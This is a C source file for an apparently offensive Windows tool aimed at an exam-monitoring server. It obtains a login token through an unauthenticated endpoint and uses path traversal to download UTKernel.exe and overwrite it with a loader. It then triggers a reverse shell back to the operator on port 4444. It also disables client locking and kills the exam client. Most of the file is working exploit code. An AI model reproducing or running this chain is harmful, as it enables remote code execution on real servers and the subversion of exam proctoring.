#include "app.h"
#include "loader_blob.h"

char g_serverRoot[MAX_PATH];
static DWORD g_serverPid = 0;
volatile LONG g_shellWant = 0;
unsigned char *g_origLocal = NULL;
DWORD g_origLocalLen = 0;
unsigned char *g_origRemote = NULL;
DWORD g_origRemoteLen = 0;
int g_deployLocal = 0;
unsigned short g_shellPort = 4444;
char g_token[1600];
char g_taskId[80];
unsigned long g_cbIp = 0;

static int is_loader(const unsigned char *d, DWORD n) {
    return d && n == loader_blob_len && memcmp(d, loader_blob, n) == 0;
}
/* downloadModule refuses to serve when Config.TaskId is empty; the chain only
 * needs a non-empty id, so write one (preferring an existing local task). */
static int fix_taskid(void) {
    unsigned char *b = NULL;
    DWORD n = 0;
    int st;
    char url[200] = "/monitor/index.html";
    char tok[1024] = "";
    char tid[64] = "1000";
    char *v;
    char path[400];

    st = http_get_t("/monitor/getDefaultPage", NULL, &b, &n);
    if (st == 200 && b) {
        v = json_val((char *)b, "\"taskId\":\"");
        if (v && *v && strcmp(v, "null") != 0 && strlen(v) < sizeof(tid)) {
            strcpy(tid, v);
            strcpy(g_taskId, v);
        }
        free(v);
        v = json_val((char *)b, "\"url\":\"");
        if (v && *v && !strchr(v, '&') && !strchr(v, '?') && strlen(v) < 180)
            strcpy(url, v);
        free(v);
    }
    free(b);

    b = NULL; n = 0;
    st = http_get_t("/mklogin/setLoginToken?ssotoken=x&ssotgt=y&username=ifitconsole",
                    NULL, &b, &n);
    if (st == 200 && b) {
        v = json_val((char *)b, "\"data\":\"");
        if (v) { strncpy(tok, v, sizeof(tok) - 1); free(v); }
    }
    free(b);
    if (!tok[0]) { logmsg("[!] 自动修复：未取得 token"); return 0; }
    strncpy(g_token, tok, sizeof(g_token) - 1);
    g_token[sizeof(g_token) - 1] = 0;

    {
        const char *jb =
            "{\"mkTaskParams\":{\"startTime\":\"2000-01-01 00:00:00\","
            "\"endTime\":\"2099-01-01 00:00:00\",\"keyword\":\"\",\"classId\":\"\","
            "\"status\":0,\"pageNum\":1,\"pageSize\":50},\"userId\":\"\"}";
        unsigned char *lb = NULL;
        DWORD ln = 0;
        int ls = http_post_json("/mktask/getLocalTaskList", tok, jb, &lb, &ln);
        char *lt = lb ? json_val((char *)lb, "\"taskId\":\"") : NULL;
        if (lt && *lt && strcmp(lt, "null") != 0 && strlen(lt) < sizeof(tid)) {
            strcpy(tid, lt);
            logmsg("[*] 自动修复：使用已有任务 %s", tid);
        } else {
            logmsg("[*] 自动修复：未取到本地任务（HTTP %d），使用 1000", ls);
        }
        free(lt);
        free(lb);
    }
    strncpy(g_taskId, tid, sizeof(g_taskId) - 1);
    g_taskId[sizeof(g_taskId) - 1] = 0;

    snprintf(path, sizeof(path), "/monitor/setDefaultPage?taskId=%s&url=%s", tid, url);
    b = NULL; n = 0;
    st = http_get_t(path, tok, &b, &n);
    logmsg("[*] 自动修复：setDefaultPage -> HTTP %d", st);
    free(b);
    return st == 200;
}
int pick_root(void) {
    BROWSEINFOA bi;
    LPITEMIDLIST id;
    int ok;
    memset(&bi, 0, sizeof(bi));
    bi.lpszTitle = zh("选择监考端安装目录（包含 Bin\\USTP_LAUNCH.exe）");
    id = SHBrowseForFolderA(&bi);
    if (!id) return 0;
    ok = SHGetPathFromIDListA(id, g_serverRoot);
    CoTaskMemFree(id);
    return ok;
}
int launch_server(void) {
    char exe[MAX_PATH], cwd[MAX_PATH];
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    int i;

    if (!g_serverRoot[0]) { logmsg("[!] 未选择服务端目录"); return 0; }
    snprintf(exe, sizeof(exe), "%s\\Bin\\USTP_LAUNCH.exe", g_serverRoot);
    snprintf(cwd, sizeof(cwd), "%s\\Bin", g_serverRoot);
    if (GetFileAttributesA(exe) == INVALID_FILE_ATTRIBUTES) {
        logmsg("[!] 找不到 %s", exe);
        return 0;
    }
    if (port_open(g_httpPort)) {
        if (server_ok()) {
            logmsg("[*] 服务端已在运行（接口正常），无需重复启动");
            return 1;
        }
        logmsg("[!] 端口 %u 已被占用，但 /monitor/index.html 无响应或 9097 未监听",
               g_httpPort);
        logmsg("[!] 这不是本工具启动的服务端，请先在“本地部署”点停止监考端");
        return 0;
    }
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));
    /* a new server session means the cached mklogin token/task is stale */
    g_token[0] = 0;
    g_taskId[0] = 0;
    logmsg("[*] 正在启动 %s", exe);
    if (!CreateProcessA(NULL, exe, NULL, NULL, FALSE, CREATE_NO_WINDOW,
                        NULL, cwd, &si, &pi)) {
        logmsg("[!] 启动失败（%lu），请以管理员运行", GetLastError());
        return 0;
    }
    g_serverPid = pi.dwProcessId;
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    logmsg("[*] 启动器 PID %lu，等待端口 %u ...", g_serverPid, g_httpPort);
    /* first start can take a while (unzip, JVM warm-up); keep the user informed */
    for (i = 0; i < 600; i++) {
        if (server_ok()) break;
        if (i && i % 20 == 0) logmsg("[*] 仍在等待服务就绪 ... (%d 秒)", i / 2);
        Sleep(500);
    }
    if (i >= 600 || !server_ok()) {
        logmsg("[!] 服务端未就绪：8091/9097 或 /monitor/index.html 检查失败");
        return 0;
    }
    logmsg("[+] 端口 %u 与服务接口已就绪", g_httpPort);
    return 1;
}
/* The launcher process usually exits after spawning java.exe, so a recorded
 * PID is not enough: ask the TCP table which PID owns the server ports. */
static int pids_on_port(unsigned short port, DWORD *out, int max) {
    DWORD size = 0;
    PMIB_TCPTABLE_OWNER_PID tab;
    int n = 0;
    DWORD i;
    GetExtendedTcpTable(NULL, &size, TRUE, AF_INET, TCP_TABLE_OWNER_PID_LISTENER, 0);
    tab = (PMIB_TCPTABLE_OWNER_PID)malloc(size ? size : 1);
    if (!tab) return 0;
    if (GetExtendedTcpTable(tab, &size, TRUE, AF_INET, TCP_TABLE_OWNER_PID_LISTENER, 0) == NO_ERROR) {
        for (i = 0; i < tab->dwNumEntries && n < max; i++) {
            if (ntohs((u_short)(tab->table[i].dwLocalPort & 0xFFFF)) == port)
                out[n++] = (DWORD)tab->table[i].dwOwningPid;
        }
    }
    free(tab);
    return n;
}
static void kill_pid(DWORD pid) {
    HANDLE h = OpenProcess(PROCESS_TERMINATE | SYNCHRONIZE, FALSE, pid);
    if (!h) return;
    TerminateProcess(h, 1);
    WaitForSingleObject(h, 3000);
    CloseHandle(h);
}
DWORD WINAPI stop_server_thread(LPVOID unused) {
    DWORD pids[24];
    int n = 0, i;
    (void)unused;
    if (g_serverPid) {
        kill_pid(g_serverPid);
        logmsg("[*] 结束启动器 PID %lu", g_serverPid);
        g_serverPid = 0;
    }
    n += pids_on_port(9097, pids + n, 24 - n);
    n += pids_on_port(g_httpPort, pids + n, 24 - n);
    for (i = 0; i < n; i++)
        kill_pid(pids[i]);
    kill_all_named("USTP_LAUNCH.exe");
    kill_all_named("ut-cache.exe");
    g_token[0] = 0;
    g_taskId[0] = 0;
    logmsg("[*] 已停止服务端（9097/%u，共 %d 个监听进程）", g_httpPort, n);
    return 0;
}
/* Local mode uses exactly the same HTTP chain as IP mode (pull + upload +
 * trigger), only the target is this machine. No direct file I/O. If the
 * monitoring server is not running, the official launcher is started first. */
DWORD WINAPI deploy_local_thread(LPVOID unused) {
    char ip[64];
    (void)unused;
    if (!server_ok()) {
        logmsg("[*] 监考端未运行，自动拉起 ...");
        if (!g_serverRoot[0] && !pick_root()) { logmsg("[!] 未选择服务端目录"); return 1; }
        if (!launch_server()) return 1;
        detect_lan_ip(ip, sizeof(ip));
        if (private_ip(inet_addr(ip))) {
            g_targetIp = inet_addr(ip);
            SetWindowTextA(g_ip, ip);
        }
        logmsg("[+] 监考端已拉起");
    }
    logmsg("[*] 本机部署（HTTP 链路，与 IP 模式一致）");
    return deploy_remote_thread(NULL);
}
DWORD WINAPI deploy_remote_thread(LPVOID unused) {
    char cfg[64];
    unsigned char *orig = NULL;
    DWORD origLen = 0;
    struct in_addr ia;
    int st;
    int patched = 0;
    (void)unused;

    if (g_shell != INVALID_SOCKET) {
        if (shell_alive()) {
            logmsg("[*] 已有可用的反弹 shell，跳过本次重复部署");
            return 0;
        }
        logmsg("[!] 上次的 shell 已失效，重新部署");
        shell_discard();
    }
    g_shellWant = 1;            /* 用户在“监考端”页手动触发的部署 */

    logmsg("[*] 目标 %s:%u", inet_ntoa(*(struct in_addr *)&g_targetIp), g_httpPort);
    g_cbIp = (ntohl(g_targetIp) >> 24) == 127 ? inet_addr("127.0.0.1")
                                              : detect_cb(g_targetIp);
    ia.s_addr = g_cbIp;
    logmsg("[*] 回连地址 %s:%u", inet_ntoa(ia), g_shellPort);

    st = http_get_t("/client/downloadModule?moduleName=../../../../../Tools/Kernel/UTKernel.exe",
                    NULL, &orig, &origLen);
    if (!(st == 200 && origLen > 2 && orig[0] == 'M' && orig[1] == 'Z')) {
        if (orig) { free(orig); orig = NULL; }
        origLen = 0;
        logmsg("[!] 拉取失败（HTTP %d），尝试修复 TaskId", st);
        if (fix_taskid()) {
            st = http_get_t("/client/downloadModule?moduleName=../../../../../Tools/Kernel/UTKernel.exe",
                            NULL, &orig, &origLen);
        }
    }
    if (st == 200 && origLen > 2 && orig[0] == 'M' && orig[1] == 'Z') {
        if (is_loader(orig, origLen)) {
            patched = 1;
            logmsg("[*] 服务端已注入，跳过上传");
        } else {
            if (g_deployLocal) {
                if (g_origLocal) free(g_origLocal);
                g_origLocal = orig;
                g_origLocalLen = origLen;
            } else {
                if (g_origRemote) free(g_origRemote);
                g_origRemote = orig;
                g_origRemoteLen = origLen;
            }
            logmsg("[+] 已拉取原始 UTKernel.exe（%lu 字节）", origLen);
        }
    } else {
        if (orig) free(orig);
        logmsg("[!] 拉取失败（HTTP %d），7z 功能在还原前不可用", st);
    }

    if (!patched) {
        if (g_deployLocal ? g_origLocal : g_origRemote) {
            if (g_deployLocal)
                st = http_upload("../../../../Tools/Kernel/UTKernel_orig.exe", g_origLocal, g_origLocalLen);
            else
                st = http_upload("../../../../Tools/Kernel/UTKernel_orig.exe", g_origRemote, g_origRemoteLen);
            logmsg("[%c] 备份上传 HTTP %d", st == 200 ? '+' : '!', st);
        }
        st = http_upload("../../../../Tools/Kernel/UTKernel.exe", loader_blob, loader_blob_len);
        logmsg("[%c] loader 上传 HTTP %d", st == 200 ? '+' : '!', st);
        if (st != 200) return 1;
    }

    snprintf(cfg, sizeof(cfg), "%s:%u\r\n", inet_ntoa(ia), g_shellPort);
    st = http_upload("../../../../Tools/Kernel/UTKernel.cfg",
                     (const unsigned char *)cfg, (DWORD)strlen(cfg));
    logmsg("[%c] cfg 上传 HTTP %d", st == 200 ? '+' : '!', st);
    if (st != 200) return 1;

    logmsg("[*] 开始监听并触发 ...");
    {
        SOCKET s = INVALID_SOCKET;
        /* trigger after listener is up */
        {
            SOCKET srv = socket(AF_INET, SOCK_STREAM, 0);
            struct sockaddr_in a;
            DWORD timeout = 60000;
            memset(&a, 0, sizeof(a));
            a.sin_family = AF_INET;
            a.sin_port = htons(g_shellPort);
            a.sin_addr.s_addr = INADDR_ANY;
            if (bind(srv, (struct sockaddr *)&a, sizeof(a)) != 0 || listen(srv, 1) != 0) {
                logmsg("[!] 端口 %u 被占用", g_shellPort);
                closesocket(srv);
                return 1;
            }
            setsockopt(srv, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));
            trigger_shell();
            s = accept(srv, NULL, NULL);
            closesocket(srv);
        }
        if (s == INVALID_SOCKET) { logmsg("[!] 未收到 shell（防火墙？）"); return 1; }
        if (!g_shellWant) {
            closesocket(s);
            logmsg("[*] 本地部署已取消自动反弹连接，请到“监考端”页手动连接");
            return 1;
        }
        {
            /* the listening socket set a 60 s SO_RCVTIMEO to bound accept();
             * Windows propagates it to the accepted socket, which then makes
             * an idle shell look disconnected after exactly 60 s. */
            DWORD zero = 0;
            setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&zero, sizeof(zero));
            setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char *)&zero, sizeof(zero));
        }
        g_shell = s;
    }
    shell_ready();
    return 0;
}
/* Pull Tools\Kernel\UTKernel_orig.exe from the target (works even when the
 * loader was installed by an earlier run, since the backup stays on disk). */
static int fetch_backup(unsigned char **out, DWORD *len) {
    int st = http_get_t("/client/downloadModule?moduleName=../../../../../Tools/Kernel/UTKernel_orig.exe",
                        NULL, out, len);
    if (!(st == 200 && *len > 2 && (*out)[0] == 'M' && (*out)[1] == 'Z')) {
        if (*out) { free(*out); *out = NULL; *len = 0; }
        if (fix_taskid())
            st = http_get_t("/client/downloadModule?moduleName=../../../../../Tools/Kernel/UTKernel_orig.exe",
                            NULL, out, len);
    }
    return st == 200 && *len > 2 && (*out)[0] == 'M' && (*out)[1] == 'Z';
}
DWORD WINAPI restore_remote_thread(LPVOID unused) {
    int st;
    int mine = 0;
    unsigned char *d = g_origRemote;
    DWORD dl = g_origRemoteLen;
    (void)unused;
    if (!d) {
        if (!fetch_backup(&d, &dl)) {
            logmsg("[!] 没有备份：本次未拉取到原文件，服务器上也没有 UTKernel_orig.exe");
            return 1;
        }
        mine = 1;
        logmsg("[*] 已从服务器取回 UTKernel_orig.exe 备份");
    }
    st = http_upload("../../../../Tools/Kernel/UTKernel.exe", d, dl);
    if (mine) free(d);
    logmsg("[%c] 远程还原 HTTP %d", st == 200 ? '+' : '!', st);
    return 0;
}
int api_token(void) {
    if (g_token[0]) return 1;
    fix_taskid();
    return g_token[0] != 0;
}
static int copy_logs_from(const char *dir, const char *dst, const char *tag) {
    char pat[MAX_PATH], f[MAX_PATH], out[MAX_PATH];
    WIN32_FIND_DATAA fd;
    HANDLE h;
    int n = 0;
    snprintf(pat, sizeof(pat), "%s\\*.log", dir);
    h = FindFirstFileA(pat, &fd);
    if (h == INVALID_HANDLE_VALUE) return 0;
    do {
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
        snprintf(f, sizeof(f), "%s\\%s", dir, fd.cFileName);
        snprintf(out, sizeof(out), "%s\\%s_%s", dst, tag, fd.cFileName);
        if (CopyFileA(f, out, FALSE)) n++;
    } while (FindNextFileA(h, &fd));
    FindClose(h);
    return n;
}
static int copy_logs_tree(const char *dir, const char *dst, const char *tag,
                          int depth, int *seq) {
    char pat[MAX_PATH], f[MAX_PATH], out[MAX_PATH];
    WIN32_FIND_DATAA fd;
    HANDLE h;
    int n = 0;
    if (depth > 5) return 0;
    snprintf(pat, sizeof(pat), "%s\\*", dir);
    h = FindFirstFileA(pat, &fd);
    if (h == INVALID_HANDLE_VALUE) return 0;
    do {
        const char *ext;
        if (!strcmp(fd.cFileName, ".") || !strcmp(fd.cFileName, "..")) continue;
        snprintf(f, sizeof(f), "%s\\%s", dir, fd.cFileName);
        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            n += copy_logs_tree(f, dst, tag, depth + 1, seq);
            continue;
        }
        ext = strrchr(fd.cFileName, '.');
        if (!ext || _stricmp(ext, ".log") != 0) continue;
        snprintf(out, sizeof(out), "%s\\%s_%d_%s", dst, tag, ++(*seq), fd.cFileName);
        if (CopyFileA(f, out, FALSE)) n++;
    } while (FindNextFileA(h, &fd));
    FindClose(h);
    return n;
}
static DWORD WINAPI export_logs_thread(LPVOID p) {
    char *zip = (char *)p;
    char base[MAX_PATH], tmp[MAX_PATH], cmd[2200], m[600];
    int n = 0;
    GetTempPathA(sizeof(base), base);
    snprintf(tmp, sizeof(tmp), "%sIFIT_logs_%lu_%lu", base,
             (unsigned long)GetCurrentProcessId(), (unsigned long)GetTickCount());
    CreateDirectoryA(tmp, NULL);
    if (g_clientRoot[0]) {
        char d[MAX_PATH];
        snprintf(d, sizeof(d), "%s\\log", g_clientRoot);
        n += copy_logs_from(d, tmp, "client");
        {
            char ini[MAX_PATH], out[MAX_PATH];
            snprintf(ini, sizeof(ini), "%s\\bin\\shell.ini", g_clientRoot);
            snprintf(out, sizeof(out), "%s\\shell.ini", tmp);
            if (CopyFileA(ini, out, FALSE)) n++;
        }
    }
    if (g_serverRoot[0]) {
        char d[MAX_PATH];
        int seq = 0;
        snprintf(d, sizeof(d), "%s\\Logs", g_serverRoot);
        n += copy_logs_tree(d, tmp, "server", 0, &seq);
        snprintf(d, sizeof(d), "%s\\log", g_serverRoot);
        n += copy_logs_from(d, tmp, "serverflat");
        /* 服务端常把 java 日志写在 Bin 下 */
        snprintf(d, sizeof(d), "%s\\Bin\\Logs", g_serverRoot);
        n += copy_logs_tree(d, tmp, "serverbin", 0, &seq);
        snprintf(d, sizeof(d), "%s\\Bin\\log", g_serverRoot);
        n += copy_logs_tree(d, tmp, "serverbinlog", 0, &seq);
        /* 3012 注入的现场文件 */
        {
            char f[MAX_PATH], out[MAX_PATH];
            snprintf(f, sizeof(f), "%s\\Tools\\Kernel\\push3012.log", g_serverRoot);
            snprintf(out, sizeof(out), "%s\\3012_push3012.log", tmp);
            if (CopyFileA(f, out, FALSE)) n++;
            snprintf(f, sizeof(f), "%s\\Tools\\Kernel\\push3012.ini", g_serverRoot);
            snprintf(out, sizeof(out), "%s\\3012_push3012.ini", tmp);
            if (CopyFileA(f, out, FALSE)) n++;
        }
    }
    if (g_guiLogPath[0]) {
        char out[MAX_PATH];
        snprintf(out, sizeof(out), "%s\\debugtools.log", tmp);
        if (CopyFileA(g_guiLogPath, out, FALSE)) n++;
    }
    {
        char out[MAX_PATH];
        snprintf(out, sizeof(out), "%s\\ifit_ps.log", tmp);
        if (CopyFileA("C:\\Windows\\Temp\\ifit_ps.log", out, FALSE)) n++;
        snprintf(out, sizeof(out), "%s\\ifit_shell_out.log", tmp);
        if (CopyFileA("C:\\Windows\\Temp\\ifit_shell_out.log", out, FALSE)) n++;
        snprintf(out, sizeof(out), "%s\\ifit_s1.log", tmp);
        if (CopyFileA("C:\\Windows\\Temp\\ifit_s1.log", out, FALSE)) n++;
    }
    snprintf(m, sizeof(m), "[*] 导出日志：收集 %d 个文件，压缩中...", n);
    g3log(m);
    snprintf(cmd, sizeof(cmd),
             "powershell -NoProfile -ExecutionPolicy Bypass -Command "
             "\"Compress-Archive -Path '%s\\*' -DestinationPath '%s' -Force\"",
             tmp, zip);
    run_hidden(cmd);
    if (GetFileAttributesA(zip) != INVALID_FILE_ATTRIBUTES) {
        snprintf(m, sizeof(m), "[+] 日志已导出 -> %s", zip);
        g3log(m);
        ShellExecuteA(NULL, "open", zip, NULL, NULL, SW_SHOWNORMAL);
    } else {
        snprintf(m, sizeof(m), "[!] 压缩失败，日志已放在 %s", tmp);
        g3log(m);
        ShellExecuteA(NULL, "open", tmp, NULL, NULL, SW_SHOWNORMAL);
    }
    free(zip);
    return 0;
}
void export_logs_dialog(void) {
    OPENFILENAMEA ofn;
    char path[MAX_PATH];
    SYSTEMTIME st;
    GetLocalTime(&st);
    snprintf(path, sizeof(path), "IFIT_logs_%04d%02d%02d_%02d%02d%02d.zip",
             st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond);
    memset(&ofn, 0, sizeof(ofn));
    ofn.lStructSize = sizeof(ofn);
    ofn.hwndOwner = g_main;
    ofn.lpstrFilter = "Zip (*.zip)\0*.zip\0All (*.*)\0*.*\0";
    ofn.lpstrFile = path;
    ofn.nMaxFile = MAX_PATH;
    ofn.lpstrDefExt = "zip";
    ofn.Flags = OFN_OVERWRITEPROMPT | OFN_PATHMUSTEXIST;
    if (GetSaveFileNameA(&ofn)) {
        char *p = _strdup(path);
        if (p) CreateThread(NULL, 0, export_logs_thread, p, 0, NULL);
    }
}
DWORD WINAPI start_server_thread(LPVOID unused) {
    char ip[64];
    (void)unused;
    g_shellWant = 0;            /* 本地部署不自动连接反弹 shell */
    read_ports();
    if (!g_serverRoot[0]) { g3log("[!] 未选择监考端目录"); return 1; }
    if (launch_server()) {
        ip[0] = 0;
        detect_lan_ip(ip, sizeof(ip));
        if (private_ip(inet_addr(ip))) {
            g_targetIp = inet_addr(ip);
            SetWindowTextA(g_ip, ip);
            {
                char m[160];
                snprintf(m, sizeof(m), "[+] 监考端已启动，目标 IP 已填入 %s", ip);
                g3log(m);
            }
        } else {
            g3log("[+] 监考端已启动");
        }
    } else {
        g3log("[!] 监考端启动失败");
        return 1;
    }
    /* 产品 agent 会在服务起来后按 isStartUp 自动拉起全屏考生端；本地部署
     * 只允许通过“启动考生端/一键部署”触发，这里先清标志并关掉已自动起来
     * 的窗口（agent 每次轮询都会看这个标志，所以多清几次）。 */
    {
        int i;
        unsigned char *b;
        DWORD n;
        g_srvBusy = 1;
        for (i = 0; i < 10; i++) { if (api_token()) break; Sleep(500); }
        for (i = 0; i < 6; i++) {
            b = NULL; n = 0;
            http_get_t("/monitor/lockClient?lockStatus=0", g_token, &b, &n);
            free(b);
            if (find_process("ExamClient.exe"))
                kill_all_named("ExamClient.exe");
            Sleep(700);
        }
        g_srvBusy = 0;
        g3log("[*] 已阻止服务端自动拉起考生端（请在“启动考生端/一键部署”触发）");
    }
    return 0;
}
